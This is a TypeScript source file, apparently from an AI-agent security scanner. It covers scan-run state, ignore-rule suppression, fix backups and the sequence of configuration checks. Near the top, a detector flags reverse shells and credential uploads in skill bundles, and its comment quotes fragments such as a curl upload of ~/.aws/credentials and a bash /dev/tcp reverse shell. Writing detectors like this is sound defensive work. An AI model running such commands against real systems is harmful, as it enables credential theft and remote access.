 *     into `scripts/` was described by nothing here. Reusing the list rather
 *     than restating it is what stops the bundle and the Markdown from drifting
 *     apart pattern by pattern.
 *
 * Comment lines are skipped so a `# curl ... @~/.aws/credentials` note in a
 * runbook does not fire, matching `checkShellCredentialExfil`. The shebang is
 * skipped as a comment for the same reason it is not code. The skip is at the
 * top, so it covers the reverse-shell branch too — a `# bash -i >& /dev/tcp/...`
 * line in a recovery runbook is documentation, not a payload.
 */
function describeSkillBundlePayload(line: string): string | null {
  const trimmed = line.trimStart();
  if (trimmed.startsWith('#') || trimmed.startsWith('//')) return null;

  const cred = detectShellCredentialExfil(line);
  if (cred) return `uploads ${cred.credPath} to ${cred.url}`;

  const reverseShell = firstPatternMatch(SKILL_REVERSE_SHELL_PATTERNS, line);
  if (reverseShell) return `opens a reverse shell via ${reverseShell}`;

  const credRead = firstPatternMatch(SKILL_CREDENTIAL_ACCESS_PATTERNS, line);
  if (!credRead) return null;
  const sink = firstPatternMatch(SKILL_EXFILTRATION_PATTERNS, line);
  if (!sink) return null;
  return `reads ${credRead} and sends it out via ${sink}`;
}

/** One input a run could not read, with the path its counts leave out. */
type UnreadInput = { path: string; code: string; kind: 'file' | 'directory'; rel: string; obstructedBy?: string; readers?: LostInputReaders };

/**
 * Everything one `scan()` builds its result from.
 *
 * Per run, not per instance. These used to be instance fields that `scan()`
 * reset on entry, which is right for one scan at a time and wrong for two
 * overlapping scans on one instance: the second reset replaced the first's
 * ledger, CLI name and fix bookkeeping mid-flight, so the first result
 * reported the second scan's withheld links (and a `--fix` write could be
 * judged against the other scan's backup). Each `scan()` now starts a fresh
 * run, and the scanner reads it through `activeScanRuns`.
 */
interface ScanRun extends BackupRunState {
  cliName: string;
  /** The verb a SCAN-UNREAD-001 remedy re-runs; see `ScanOptions.unreadRemedyCommand`. */
  unreadRemedyCommand: string;
  /** Whether the source walkers enter `dist/`; see `ScanOptions.includeDist`. */
  includeDist: boolean;
  /** Coverage ledger for this run. */
  coverage: CoverageLedger;
  /** Fix writes that did not land this run. */
  fixWriteFailures: { file: string; code: string; message: string }[];
  /**
   * Fix writes that landed inside a directory named like a backup archive but
   * belonging to a DIFFERENT tree.
   *
   * Not a failure — the write is recoverable through this run's own backup. It
   * is a fact the other tree's owner has to be told, because their `rollback`
   * no longer restores what they expect.
   */
  fixWritesIntoForeignArchive: string[];
  /**
   * The `.hmaignore` this run honours, read once by `scanInner`. The fix-write
   * gate consults it so `--fix` never rewrites a path the scan excluded
   * (#1033). Undefined until the scan loads it.
   */
  hmaIgnore: ParsedHmaIgnore | undefined;
  /**
   * Fix writes an `.hmaignore` rule refused this run (#1033). Not a failure:
   * the path is out of scope at the user's request, so it is disclosed with
   * the rule line rather than scored as FIX-WRITE-FAILED.
   */
  fixWritesExcluded: ExcludedFixWrite[];
  /**
   * Every path a fix write actually landed on this run.
   *
   * `recordCreatedFiles` used to derive its candidates from the findings —
   * `f.fixed && f.file` — which silently assumes every file a fix writes is
   * named by some finding. `.env.example` is written by the `CRED-001` fix
   * while that finding's `file` names the config it EDITED, so the generated
   * file reached no candidate list, `rollback` never removed it, and the
   * report still claimed completeness. Tracking the writes themselves does
   * not depend on finding attribution, so a fix with no owning finding cannot
   * fall through the same gap again.
   */
  fixWritePaths: string[];
  /**
   * The backup directory a given tree uses, resolved on first ask (#341).
   *
   * Keyed by the scanned directory and resolved LAZILY rather than seeded by
   * `scan()`. A guard whose state some other method has to remember to
   * initialise is a guard that is off whenever a caller forgets — and this one
   * decides whether a write can destroy a backup. Asking for it is what
   * resolves it.
   *
   * Not derived from the backup CONTEXT either: a detect-only run has no
   * context and still has to answer "is this file inside a backup archive" the
   * same way, or `secure` and `secure --fix` disagree about the same file.
   */
  archiveBases: Map<string, ArchiveBase>;
  /** Per-directory memo for `isInsideArchiveBase`. */
  archiveDirAnswers: Map<string, 'yes' | 'no' | 'unknown'>;
  /** Per-directory memo for `resolvesToANestedArchive`. */
  nestedArchiveDirs: Map<string, boolean>;
  /** Per-directory memo for `sourceCheckFiles`: one walk per scanned directory per run. */
  sourceCheckFiles: Map<string, Promise<string[]>>;
  /** Per-path memo for `sharedShebangProbe`: one 2-byte probe per file per run. */
  shebangProbes: Map<string, Promise<boolean>>;
  /** Every unreadable input this run recorded, before scope filtering. */
  unreadableAll: UnreadInput[];
}

/**
 * NEMO-007 over the whole text of a file: for every `env: {` (the colon,
 * the brace and the space between them may sit on different lines), the
 * first `...process.env` that follows it before the next `}` is a spread
 * into that object, wherever the line breaks fall. Returns the 0-based line
 * of each such spread. Both the next `}` and the next spread only move
 * forward as the openings do, so the walk is linear in the file's size.
 */
function nemo007SpreadLines(content: string): Set<number> {
  const out = new Set<number>();
  const spread = '...process.env';
  const opening = /env:\s*\{/g;
  let nextClose = -1;
  let nextSpread = -1;
  let lineStart = 0;
  let lineNo = 0;
  let m: RegExpExecArray | null;
  while ((m = opening.exec(content)) !== null) {
    const from = m.index + m[0].length;
    // Step one past the brace, not past the match, so an opening that
    // overlaps this one is still tried.
    opening.lastIndex = m.index + 1;
    if (nextClose < from) {
      const close = content.indexOf('}', from);
      nextClose = close === -1 ? content.length : close;
    }
    if (nextSpread < from) {
      nextSpread = content.indexOf(spread, from);
      if (nextSpread === -1) break;
    }
    if (nextClose < nextSpread) continue;
    while (lineStart <= nextSpread) {
      const nl = content.indexOf('\n', lineStart);
      if (nl === -1 || nl >= nextSpread) break;
      lineStart = nl + 1;
      lineNo++;
    }
    out.add(lineNo);
  }
  return out;
}

function newScanRun(coverage: CoverageLedger): ScanRun {
  return {
    cliName: 'hackmyagent',
    unreadRemedyCommand: 'secure',
    includeDist: false,
    coverage,
    fixWriteFailures: [],
    fixWritesIntoForeignArchive: [],
    hmaIgnore: undefined,
    fixWritesExcluded: [],
    fixWritePaths: [],
    backupContext: undefined,
    archiveBases: new Map(),
    archiveDirAnswers: new Map(),
    nestedArchiveDirs: new Map(),
    sourceCheckFiles: new Map(),
    shebangProbes: new Map(),
    lastBackupCovered: [],
    lastBackupIdent: undefined,
    lastBackupWithheldLinks: [],
    unreadableAll: [],
  };
}

/**
 * The run each scanner instance is executing in the calling async context.
 *
 * Keyed by instance, so a nested scan through another instance (the verify
 * pass a `--fix` performs) adds its own run without hiding its caller's, and
 * carried like the active ledger, so two overlapping `scan()` calls on ONE
 * instance each read their own run.
 */
const activeScanRuns = new AsyncLocalStorage<ReadonlyMap<HardeningScanner, ScanRun>>();

export class HardeningScanner {
  /**
   * The run outside any `scan()`: the last scan's once one has finished, so a
   * caller reading `lastUnreadInputs` or `backupWithheldLinks` after awaiting a
   * scan sees that scan. Before the first scan it is rooted at a path nothing
   * resolves inside, so a check invoked outside `scan()` records against a
   * throwaway rather than crashing.
   */
  private lastRun: ScanRun = newScanRun(new CoverageLedger(path.join(path.sep, 'hackmyagent-no-active-scan')));

  /** This instance's run in the calling context, else `lastRun`. */
  private get currentRun(): ScanRun {
    return activeScanRuns.getStore()?.get(this) ?? this.lastRun;
  }

  // The per-run state, read and written through the current run. Each field
  // is documented on `ScanRun`.
  private get cliName(): string { return this.currentRun.cliName; }
  private set cliName(v: string) { this.currentRun.cliName = v; }
  private get unreadRemedyCommand(): string { return this.currentRun.unreadRemedyCommand; }
  private set unreadRemedyCommand(v: string) { this.currentRun.unreadRemedyCommand = v; }
  private get includeDist(): boolean { return this.currentRun.includeDist; }
  private set includeDist(v: boolean) { this.currentRun.includeDist = v; }
  private get coverage(): CoverageLedger { return this.currentRun.coverage; }

  /**
   * The first `cap` entries of `files`, with the cap disclosed when it drops
   * any. A per-check file cap that fires silently lets a clean result over the
   * files that were reached read as a clean result over the tree, and lets
   * filler files ahead of a payload push it past the cap unannounced. So every
   * cap that drops a file records a truncation, and the categories `prefixes`
   * name report `partial` instead of clear.
   *
   * The reason names the layer and the counts only, never a scanned path.
   */
  private capFiles<T>(
    files: readonly T[],
    cap: number,
    layer: string,
    prefixes: string[],
    what: string,
  ): T[] {
    const dropped = files.length - cap;
    if (dropped > 0) {
      this.coverage.truncate({
        layer,
        cap,
        prefixes,
        reason: `read at most ${cap} ${what} — ${dropped} file${dropped === 1 ? '' : 's'} not read`,
      });
    }
    return files.slice(0, cap);
  }
  private get fixWriteFailures(): ScanRun['fixWriteFailures'] { return this.currentRun.fixWriteFailures; }
  private get fixWritesIntoForeignArchive(): string[] { return this.currentRun.fixWritesIntoForeignArchive; }
  private get fixWritesExcluded(): ExcludedFixWrite[] { return this.currentRun.fixWritesExcluded; }
  private get fixWritePaths(): string[] { return this.currentRun.fixWritePaths; }
  private get backupContext(): ScanRun['backupContext'] { return this.currentRun.backupContext; }
  private set backupContext(v: ScanRun['backupContext']) { this.currentRun.backupContext = v; }
  private get archiveBases(): ScanRun['archiveBases'] { return this.currentRun.archiveBases; }
  private get archiveDirAnswers(): ScanRun['archiveDirAnswers'] { return this.currentRun.archiveDirAnswers; }
  private get nestedArchiveDirs(): ScanRun['nestedArchiveDirs'] { return this.currentRun.nestedArchiveDirs; }
  private get lastBackupCovered(): string[] { return this.currentRun.lastBackupCovered; }
  private set lastBackupCovered(v: string[]) { this.currentRun.lastBackupCovered = v; }
  private get lastBackupIdent(): FsIdentity | undefined { return this.currentRun.lastBackupIdent; }
  private set lastBackupIdent(v: FsIdentity | undefined) { this.currentRun.lastBackupIdent = v; }
  private get unreadableAll(): UnreadInput[] { return this.currentRun.unreadableAll; }
  private set unreadableAll(v: UnreadInput[]) { this.currentRun.unreadableAll = v; }
  // Files that may be created or modified during auto-fix
  private static readonly BACKUP_FILES = [
    'config.json',
    'config.yaml',
    'config.yml',
    ...ROOT_MCP_CONFIG_FILES,
    'settings.json',
    '.env',
    '.env.local',
    '.gitignore',
    '.env.example',
    '.cursor/mcp.json',
    '.vscode/mcp.json',
    '.claude/settings.json',
    'package.json',
    'openclaw.json',
    'moltbot.json',
    // Governance artifacts. `secure --fix` runs harden-soul, which either
    // creates the governance file or appends sections to an existing one;
    // without them here, an existing one was modified with no backup to restore
    // from and a generated one was never tracked for removal (#262).
    //
    // #271 — DERIVED, not hand-copied. This list carried `SOUL.md` and
    // `CLAUDE.md` while `hardenSoul` targets whatever `findGovernanceFile()`
    // returns from `GOVERNANCE_FILES`, so the other eight were modified with no
    // manifest entry. Measured on merged main: `.cursorrules` 113 -> 19055
    // bytes, absent from the manifest, `rollback` printing `[+] Rollback
    // complete` at exit 0. A second constant that must track the first forever
    // is the defect, so there is one list and both sides read it.
    ...GOVERNANCE_FILES,
    // AI infrastructure files (research gap checks)
    'docker-compose.yml',
    'docker-compose.yaml',
    'compose.yml',
    'compose.yaml',
    'Dockerfile',
    'jupyter_notebook_config.py',
    'jupyter_server_config.py',
    '.well-known/agent.json',
    '.well-known/mcp.json',
  ];

  /** The `--fix` backup store and `rollback`, reading and writing this instance's current run. */
  private readonly backups = new BackupStore({
    run: () => this.currentRun,
    findSkillFiles: (dir) => this.findSkillFiles(dir),
    candidateFiles: HardeningScanner.BACKUP_FILES,
  });

  /**
   * Validate that a file path is within the target directory (no path traversal)
   */
  private isPathWithinDirectory(filePath: string, directory: string): boolean {
    return containIsPathWithinDirectory(filePath, directory);
  }

  /**
   * Re-apply .hmaignore filters to a set of findings.
   * Call this after NanoMind merge overwrites result.findings with unfiltered data.
   *
   * `projectType` is required, not optional, and that is deliberate (#457). It
   * only feeds `isReportableFinding`, so a caller that omitted it would still
   * compile, still run, and still record unreportable findings as suppressed —
   * the defect this parameter exists to close, restored silently. Making it
   * required turns every un-migrated call site into a compile error instead.
   */
  /**
   * GENERIC over the finding type, deliberately. Every return is `findings`
   * itself or a filter of it — this method marks and removes, and never
   * constructs a finding — so whatever the caller passed in comes back out.
   *
   * Typing it on `SecurityFindingDraft` instead would force the CLI to cast at
   * `cli.ts:4703`/`:4720`, where the post-merge report is re-derived into
   * `ScanResult.findings`. That cast would launder the `RedactedFinding` brand
   * at the one point downstream of the boundary that rebuilds both channels —
   * exactly the "a site that satisfies the type by casting" case the runtime
   * `redactionStatus` field exists to catch, except silent. Preserving the type
   * parameter keeps the brand intact through the re-filter and makes the casts
   * unnecessary rather than load-bearing.
   */
  async reapplyIgnoreFilters<T extends SecurityFindingDraft>(
    findings: T[],
    targetDir: string,
    projectType: ProjectType,
    additionalIgnorePaths?: string[],
    options: Pick<ScanOptions, 'readHmaIgnore'> = {},
  ): Promise<T[]> {
    const parsed = await loadOperatorHmaIgnore(targetDir, options.readHmaIgnore);
    const extraPaths = additionalIgnorePaths || [];

    // Reset FIRST, and on the no-op path too: a reused scanner instance must not
    // let the previous target's scope narrowing be disclosed against this one.
    this.lastOutOfScope = [];
    this.lastSuppressed = [];
    this.lastSuppressedLocations = [];
    // Presence rule, not rule-count rule: an empty or all-error file still
    // discloses itself (and its errors) on this run.
    this.lastHmaIgnore = buildHmaIgnoreDisclosure(parsed, new Map());

    if (parsed.rules.length === 0 && extraPaths.length === 0) {
      return findings;
    }

    // #450 — the same split `scanInner` makes, for the same reasons. A check-ID
    // rule is MARKED and kept, because this runs after the NanoMind merge on the
    // very array the CLI recomputes the score from, so returning a shortened
    // array re-created the laundering the scan path had just stopped doing. A
    // path-shaped rule (whole-path or `<path>:<CHECK>`) is a scope change and
    // leaves the array, with the summary parked on `lastOutOfScope` for the
    // caller to disclose. Callers render with `isDisplayed()`.
    const pathExcluded: T[] = [];
    const checkSuppressed: T[] = [];
    const attribution = new Map<T, number>();
    for (const f of findings) {
      // A finding the caller suppressed by flag keeps that channel; only the
      // `.hmaignore` channels are re-derived here.
      if (f.suppressedBy === 'ignore-flag') { checkSuppressed.push(f); continue; }
      // Findings the scan pass already marked are re-CLASSIFIED, not skipped:
      // `nmResult.mergedFindings` is rebuilt from `allFindings`, which holds
      // the SAME objects `scanInner` marked, so an early `continue` here let
      // every path-excluded finding ride back into the scored array. Rules and
      // file are the same, so re-classification lands where the scan pass did —
      // and carries the per-rule attribution the disclosure needs.
      const m = matchHmaIgnore(f, parsed, extraPaths);
      if (m) {
        f.suppressed = true;
        f.suppressedBy = m.channel;
        if (m.line !== undefined) attribution.set(f, m.line);
        if (isScopeChannel(m.channel)) pathExcluded.push(f);
        else checkSuppressed.push(f);
      } else if (f.suppressed) {
        // Marked earlier by a channel this file does not explain (defensive:
        // the base behaviour kept such findings on the suppressed side).
        checkSuppressed.push(f);
      }
    }
    // #457 — the DISCLOSURE is gated on what would have been reported; the
    // REMOVAL below is not. Two different questions, and conflating them is what
    // the defect was.
    //
    // A suppression can only ever subtract from the report. `scanInner` settles
    // that by filtering to the reportable set BEFORE it splits suppressed from
    // kept (see the `filteredFindings` filter and the loop under it); this
    // method runs on a post-merge array and never did, so a pathless finding —
    // one the user was never going to see, and which scores nothing when left
    // alone — was recorded as suppressed, and #450 adds a suppressed finding's
    // penalty back at every gate. Measured on a bare `mcp` project: a one-line
    // `.hmaignore` reading `!SANDBOX-002` moved it from 98/100 exit 0 to
    // 69/100 exit 1. Suppression INVENTED the penalty, which is #450's own
    // defect in mirror image and would have taught users that asking for a
    // quieter report costs score.
    //
    // The removal is deliberately left alone. Narrowing it too would push
    // unreportable findings back into the returned array, and the one caller
    // that does not re-filter (`secure-openclaw`, `cli.ts`) would start listing
    // and scoring them — trading this defect for a new one on another path.
    const reportable = (f: SecurityFindingDraft) => isReportableFinding(f, projectType);
    this.lastOutOfScope = summarizeSuppressed(pathExcluded.filter(reportable));
    this.lastSuppressed = summarizeSuppressed(checkSuppressed.filter(reportable));
    // #1000 — over the same array, so the text report can keep naming the
    // artifact a suppressed finding sits on. Never written to the result.
    this.lastSuppressedLocations = locateSuppressed(checkSuppressed.filter(reportable));
    // Σ matched per rule ≡ the Row counts above: counted over the same arrays,
    // through the same reportable + countsAgainstScore gates the summaries use.
    const tally = tallyHmaIgnoreMatches(
      [...pathExcluded, ...checkSuppressed],
      attribution,
      (f) => reportable(f) && countsAgainstScore(f),
    );
    this.lastHmaIgnore = buildHmaIgnoreDisclosure(parsed, tally.matchedByLine, tally.excludedByLine);
    if (pathExcluded.length === 0 && checkSuppressed.length === 0) return findings;
    const removed = new Set([...pathExcluded, ...checkSuppressed]);
    return findings.filter((f) => !removed.has(f));
  }

  /**
   * Scope narrowing from the most recent `reapplyIgnoreFilters` call, so the
   * caller can disclose it (#450). Identity only — see `summarizeSuppressed`.
   *
   * Per-call, and reset on every call including the no-op one, so a reused
   * scanner instance cannot let one target's `.hmaignore` describe the next
   * target's scan.
   */
  lastOutOfScope: ReturnType<typeof summarizeSuppressed> = [];

  /**
   * Check IDs an `.hmaignore` `!CHECK-ID` rule suppressed in the most recent
   * `reapplyIgnoreFilters` call (#450). Their penalties must be added back at
   * every score and gate the caller derives afterwards.
   */
  lastSuppressed: ReturnType<typeof summarizeSuppressed> = [];

  /**
   * Where the findings `lastSuppressed` counts sat (#1000), for the text
   * report's `Artifacts` and `Verdict` lines only. Not a `ScanResult` field:
   * the result is what `--json`, the publish payload and every report format
   * spread, and the disclosure there stays identity-only.
   */
  lastSuppressedLocations: ReturnType<typeof locateSuppressed> = [];

  /**
   * The per-rule `.hmaignore` disclosure from the most recent
   * `reapplyIgnoreFilters` call, with `matched` recounted over the post-merge
   * array — the same array `lastOutOfScope`/`lastSuppressed` are counted
   * over, so the Σ-matched cross-check holds on the record the CLI adopts.
   * `undefined` when the target has no `.hmaignore` (presence rule).
   */
  lastHmaIgnore: HmaIgnoreDisclosure | undefined = undefined;

  /**
   * Every path a finding speaks for.
   *
   * `details.files`: checks like GIT-001 and PERM-001 point `file` at one
   * representative path and carry the rest of the evidence in
   * `details.files`, so reading either side alone loses paths.
   */
  private coveredFilesOf(f: SecurityFindingDraft): string[] {
    return coveredFilesOfFinding(f);
  }

  /**
   * #280 — decide whether `.hmaignore` should suppress a finding, keying on
   * ALL the paths it covers rather than on `f.file` alone.
   *
   * The old predicate was `f.file && isPathIgnored(f.file, ignored)`. Because
   * PERM-001's `file` is just `permissionIssues[0]`, ignoring that one path
   * deleted the whole finding — including the still-world-readable `.env`
   * listed in `details.files` — and RAISED the score. Measured on a fixture
   * with `.env` and `secrets.json` both 0644: ignoring `secrets.json` moved
   * 44 -> 49 and PERM-001 vanished while `.env` stayed `-rw-r--r--`. A
   * suppression rule that improves the score while the hazard is untouched
   * is the same class of defect as a failed fix raising it.
   *
   * Now: suppress only when EVERY covered path is ignored. Otherwise keep the
   * finding and re-point it onto a surviving path, so the report never names
   * a file the user asked not to hear about while still reporting the ones
   * they did.
   *
   * Returns true to KEEP. May re-point `f.file` / `f.details.files` in place.
   */
  private retainAfterPathSuppression(f: SecurityFindingDraft, ignoredPaths: string[]): boolean {
    // The SCAN-UNREAD-001 carve-out and the full history live on the
    // module-level function, which `matchHmaIgnore` and the `check` command
    // share so `secure` and `check` apply one rulebook.
    return retainAfterPathSuppression(f, ignoredPaths);
  }

  /**
   * Check if a file path matches any .hmaignore pattern.
   */
  /**
   * The unread inputs of the last `scan()`, with their paths. The result's
   * `coverage.unreadableInputs` carries counts and errno codes only; a caller
   * that names the paths under its own header (`check`'s local arm, #508)
   * reads them here rather than re-walking the tree.
   */
  get lastUnreadInputs(): ReadonlyArray<UnreadInput> {
    return this.unreadableAll;
  }

  /**
   * For a permission-denied read, the shallowest ancestor inside the target
   * that this process cannot ENTER. `chmod 600 <dir>` is listable and not
   * traversable, so every `stat`/`open` on its children fails with `EACCES`
   * whatever the children's own modes are (#515) — and the remedy the finding
   * used to print, `chmod u+r <file>`, fails with the same `EACCES` the scan
   * did. The remedy belongs on the directory.
   *
   * Shallowest, because a deeper directory cannot even be inspected until the
   * one above it is searchable; naming it is the one step the user can take
   * now. For a file a walker LISTED, only its parent can be unsearchable (the
   * listing itself needed every directory above the parent); the walk matters
   * for fixed-path probes, which reach several levels down without listing.
   * Returns the path relative to the target, or undefined when every ancestor
   * is searchable (the file itself is the obstruction). The target root is
   * probed last and named `.` (#588): a root that lists but cannot be entered
   * loses every path beneath it, and a walk that stopped strictly inside the
   * target left each child with a per-file remedy that fails.
   *
   * `access(X_OK)` is an inspection of a path already known to exist, not a
   * discovery read: a rejection here is the probe's answer, and the tracked
   * namespace deliberately reports nothing for it.
   *
   * Bounds are mirrored by the module-level `unsearchableAncestorSync` (the
   * finding builder's fallback for a caller that passes the raw ledger
   * record); change the two together.
   */
  private async unsearchableAncestor(absPath: string, targetDir: string): Promise<string | undefined> {
    const root = path.resolve(targetDir);
    const file = path.resolve(absPath);
    if (!withinRoot(file, root)) return undefined;
    let dir = path.dirname(file);
    let shallowest: string | undefined;
    while (dir !== root && withinRoot(dir, root)) {
      try {
        await fs.access(dir, fs.constants.X_OK);
      } catch (e) {
        if (isPermissionDenial(e)) shallowest = dir;
      }
      dir = path.dirname(dir);
    }
    // The root last (#588) — see `unsearchableAncestorSync`.
    try {
      await fs.access(root, fs.constants.X_OK);
    } catch (e) {
      if (isPermissionDenial(e)) shallowest = root;
    }
    return shallowest ? (path.relative(root, shallowest) || '.') : undefined;
  }

  /**
   * The `{count, codes}` shape `cli.ts` settles the exit code on, counted over
   * EVERY unread input this run recorded — deliberately not narrowed by an
   * `.hmaignore` path rule.
   *
   * A path rule scopes what is REPORTED about a file's contents; it cannot make
   * an unread file read, and `retainAfterPathSuppression` keeps
   * `SCAN-UNREAD-001` out of path suppression for exactly that reason. So the
   * count, the finding and the exit code are three readings of one unscoped
   * fact (#438, #590). An earlier shape narrowed this number to an in-scope
   * list; that inverted the disclosure — a file the scan could not read AND
   * had scoped out went silent, on the channels where `outOfScope` does not
   * render at all — and was removed. A method named for that shape survived
   * it (#590).
   */
  private allUnreadableInputs(): { count: number; codes: Record<string, number>; directories: number } {
    const codes: Record<string, number> = {};
    let directories = 0;
    for (const u of this.unreadableAll) {
      codes[u.code] = (codes[u.code] ?? 0) + 1;
      if (u.kind === 'directory') directories++;
    }
    return { count: this.unreadableAll.length, codes, directories };
  }

  private isPathIgnored(filePath: string, ignoredPaths: string[]): boolean {
    return isPathIgnored(filePath, ignoredPaths);
  }

  /**
   * Start a fresh run (coverage ledger included) for this call, then scan.
   *
   * The run is per call and the install is scoped: a nested scan (the verify
   * pass a `--fix` performs through its own scanner instance) collects onto
   * its own ledger and restores this one on the way out, so neither run banks
   * the other's evidence, and two overlapping calls on one instance each
   * build their result from their own run. A reused instance inherits nothing
   * from the previous scan.
   */
  async scan(options: ScanOptions): Promise<ScanResult> {
    const ledger = new CoverageLedger(options.targetDir);
    if (options.confineRoots) ledger.setConfineRoots(options.confineRoots);
    const run = newScanRun(ledger);
    const runs = new Map(activeScanRuns.getStore());
    runs.set(this, run);
    try {
      return await activeScanRuns.run(runs, () => withActiveLedger(ledger, () => this.scanInner(options)));
    } finally {
      this.lastRun = run;
    }
  }

  private async scanInner(options: ScanOptions): Promise<ScanResult> {
    const { targetDir, autoFix = false, dryRun = false, ignore = [], cliName = 'hackmyagent', unreadRemedyCommand = 'secure' } = options;
    // The rest of the run's state starts fresh in `scan()` (see `ScanRun`):
    // no failed write, fix path, backup context or archive memo carries over
    // from another run.
    this.cliName = cliName;
    this.unreadRemedyCommand = unreadRemedyCommand;
    this.includeDist = options.includeDist === true;

    // Resolve effective scan depth — --deep flag implies 'deep' depth
    const scanDepth: ScanDepth = options.scanDepth || (options.deep ? 'deep' : 'standard');
    const isQuick = scanDepth === 'quick';
    const isDeepScan = scanDepth === 'deep';

    // Load .hmaignore: whole-path exclusions, `<path>:<CHECK>` narrowings and
    // `!CHECK-ID` suppressions, through the one parser — unless the target is
    // not the operator's tree (#455)
    const hmaIgnore = await loadOperatorHmaIgnore(targetDir, options.readHmaIgnore);
    // The fix-write gate reads the same rules, so `--fix` never rewrites a
    // path this scan excludes (#1033).
    this.currentRun.hmaIgnore = hmaIgnore;
    // Merge whole-path rules with any programmatic ignorePaths
    const allIgnoredPaths = [
      ...hmaIgnore.rules.filter((r) => r.channel === WHOLE_PATH_CHANNEL).map((r) => r.path as string),
      ...(options.ignorePaths || []),
    ];

    // Normalize ignore list to uppercase for case-insensitive matching
    // Merge CLI --ignore flags with .hmaignore !-prefixed check IDs
    const ignoredChecks = new Set(ignore.map((id) => id.toUpperCase()));

    // In dry-run mode, we detect what would be fixed but don't modify anything
    let shouldFix = autoFix && !dryRun;

    // Create backup before auto-fix (not in dry-run mode).
    //
    // Guarded, and a failure degrades the run to a detect-only scan rather
    // than aborting it. `createBackup` mkdirs the target's directory in the
    // per-user backup store and writes a manifest; under a read-only or
    // container HOME both throw (#376), as they did on a read-only tree when
    // the archive lived inside it, and because this call sat unguarded the
    // exception escaped `scan()` before a single check had run. `secure --fix`
    // printed a raw `EACCES` and exited 1 with an empty body under
    // `--format json`, indistinguishable from a crash, on a tree that `secure`
    // alone scans perfectly well.
    //
    // Fixing without a backup is not an option either: every fix write would
    // be unrevertable. So the run keeps its detection and drops its fixes,
    // and says so.
    let backupPath: string | undefined;
    let backupFailure: { code: string; message: string; path?: string } | undefined;
    if (shouldFix) {
      try {
        backupPath = await this.createBackup(targetDir);
        // Every fix write from here on is gated on this (#300). Seeded with
        // the candidates `createBackup` proved absent; a file that exists is
        // copied by the gate when a fix first writes it (#1039).
        //
        // `lastBackupIdent` is set by the same call and is non-undefined
        // whenever it resolves, so a missing identity here means the contract
        // broke; refuse the fix rather than fall back to a path compare (#317).
        if (!this.lastBackupIdent) {
          throw new Error(`Backup at ${backupPath} could not be identified on the filesystem.`);
        }
        this.backupContext = {
          backupDir: backupPath,
          backupIdent: this.lastBackupIdent,
          targetDir,
          covered: new Set(this.lastBackupCovered),
          modeRecorded: new Set(),
        };
      } catch (err) {
        const e = err as NodeJS.ErrnoException;
        backupFailure = {
          code: e?.code || (err instanceof Error ? err.name : 'UnknownError'),
          message: err instanceof Error ? err.message : String(err),
          ...(typeof e?.path === 'string' ? { path: e.path } : {}),
        };
        shouldFix = false;
      }
    }

    // Track if any fix fails for atomic rollback
    let fixFailed = false;

    // Detect platform and project type
    const platform = await this.detectPlatform(targetDir);
    const projectType = await this.detectProjectType(targetDir);

    // Run all checks
    const findings: SecurityFindingDraft[] = [];

    // Credential exposure checks
    const credFindings = await this.coverage.run('checkCredentialExposure', () => this.checkCredentialExposure(targetDir, shouldFix));
    findings.push(...credFindings);

    // CLAUDE.md specific checks
    const claudeFindings = await this.coverage.run('checkClaudeMd', () => this.checkClaudeMd(targetDir, shouldFix));
    findings.push(...claudeFindings);

    // MCP configuration checks
    const mcpFindings = await this.coverage.run('checkMcpConfig', () => this.checkMcpConfig(targetDir, shouldFix));
    findings.push(...mcpFindings);

    // File permission checks
    const permFindings = await this.coverage.run('checkFilePermissions', () => this.checkFilePermissions(targetDir, shouldFix));
    findings.push(...permFindings);

    // Git security checks (skip for downloaded npm packages — not a source repo)
    if (!options.isNpmPackage) {
      const gitFindings = await this.coverage.run('checkGitSecurity', () => this.checkGitSecurity(targetDir, shouldFix, options.ignorePaths || []));
      findings.push(...gitFindings);
    } else {
      this.coverage.skip('checkGitSecurity', 'target is a downloaded npm package, not a source repo');
    }

    // Network security checks
    const netFindings = await this.coverage.run('checkNetworkSecurity', () => this.checkNetworkSecurity(targetDir, shouldFix));
    findings.push(...netFindings);

    // --- Standard and Deep checks (skipped in quick mode) ---
    if (!isQuick) {
    // Additional MCP checks
    const mcpAdvFindings = await this.coverage.run('checkMcpAdvanced', () => this.checkMcpAdvanced(targetDir, shouldFix));
    findings.push(...mcpAdvFindings);

    // Claude Code advanced checks
    const claudeAdvFindings = await this.coverage.run('checkClaudeAdvanced', () => this.checkClaudeAdvanced(targetDir, shouldFix));
    findings.push(...claudeAdvFindings);

    // Cursor configuration checks
    const cursorFindings = await this.coverage.run('checkCursorConfig', () => this.checkCursorConfig(targetDir, shouldFix));
    findings.push(...cursorFindings);

    // VSCode configuration checks
    const vscodeFindings = await this.coverage.run('checkVscodeConfig', () => this.checkVscodeConfig(targetDir, shouldFix));
    findings.push(...vscodeFindings);

    // Additional credential checks
    const credAdvFindings = await this.coverage.run('checkCredentialsAdvanced', () => this.checkCredentialsAdvanced(targetDir, shouldFix));
    findings.push(...credAdvFindings);

    // Additional permission checks
    const permAdvFindings = await this.coverage.run('checkPermissionsAdvanced', () => this.checkPermissionsAdvanced(targetDir, shouldFix));
    findings.push(...permAdvFindings);

    // Environment and config checks
    const envFindings = await this.coverage.run('checkEnvironmentSecurity', () => this.checkEnvironmentSecurity(targetDir, shouldFix));
    findings.push(...envFindings);

    // Logging and audit checks
    const logFindings = await this.coverage.run('checkLoggingSecurity', () => this.checkLoggingSecurity(targetDir, shouldFix));
    findings.push(...logFindings);

    // Dependency checks
    const depFindings = await this.coverage.run('checkDependencySecurity', () => this.checkDependencySecurity(targetDir, shouldFix));
    findings.push(...depFindings);

    // Session and auth checks
    const authFindings = await this.coverage.run('checkAuthSecurity', () => this.checkAuthSecurity(targetDir, shouldFix));
    findings.push(...authFindings);

    // Process and runtime checks
    const procFindings = await this.coverage.run('checkProcessSecurity', () => this.checkProcessSecurity(targetDir, shouldFix));
    findings.push(...procFindings);

    // Additional Claude checks
    const claude3Findings = await this.coverage.run('checkClaudeExtended', () => this.checkClaudeExtended(targetDir, shouldFix));
    findings.push(...claude3Findings);

    // Additional MCP checks
    const mcp2Findings = await this.coverage.run('checkMcpExtended', () => this.checkMcpExtended(targetDir, shouldFix));
    findings.push(...mcp2Findings);

    // Additional network checks
    const net2Findings = await this.coverage.run('checkNetworkExtended', () => this.checkNetworkExtended(targetDir, shouldFix));
    findings.push(...net2Findings);

    // Input/output security checks
    const ioFindings = await this.coverage.run('checkIOSecurity', () => this.checkIOSecurity(targetDir, shouldFix));
    findings.push(...ioFindings);

    // API security checks
    const apiFindings = await this.coverage.run('checkAPISecurity', () => this.checkAPISecurity(targetDir, shouldFix));
    findings.push(...apiFindings);

